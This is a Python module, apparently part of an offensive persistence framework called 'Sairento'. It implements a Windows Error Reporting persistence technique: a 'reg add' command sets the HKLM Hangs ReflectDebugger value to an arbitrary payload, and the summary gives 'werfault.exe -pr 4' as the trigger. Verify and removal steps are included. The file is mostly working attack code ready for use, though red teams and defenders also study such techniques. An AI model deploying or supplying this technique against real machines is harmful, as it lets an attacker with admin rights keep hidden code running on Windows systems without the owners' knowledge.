"""Windows Error Reporting ReflectDebugger registry persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param
from ...core.models import ShellStep, Step

HANGS_KEY = r"HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting\Hangs"


class WerfaultTechnique(SairentoTechnique):
    id = "win-werfault"
    name = "Registry Werfault (HKLM)"
    platform = "windows"
    privilege = "admin"
    difficulty = 2
    summary = (
        "Sets HKLM\\...\\Windows Error Reporting\\Hangs\\ReflectDebugger to the payload. "
        "Trigger with: werfault.exe -pr 4."
    )
    params = [name_param(), payload_param(r"C:\Tools\payload.exe")]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        return no_quotes_newlines(params, ["payload"])

    def install_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"]
        return [
            ShellStep(
                f'reg add "{HANGS_KEY}" /v "ReflectDebugger" /t REG_SZ /d "{payload}" /f',
                "Set ReflectDebugger value",
            )
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        return [
            ShellStep(
                f'reg delete "{HANGS_KEY}" /v "ReflectDebugger" /f >nul 2>&1',
                "Delete ReflectDebugger value",
                ignore_error=True,
            )
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        return [
            ShellStep(
                f'reg query "{HANGS_KEY}" /v "ReflectDebugger" >nul 2>&1',
                "Query ReflectDebugger value",
            )
        ]
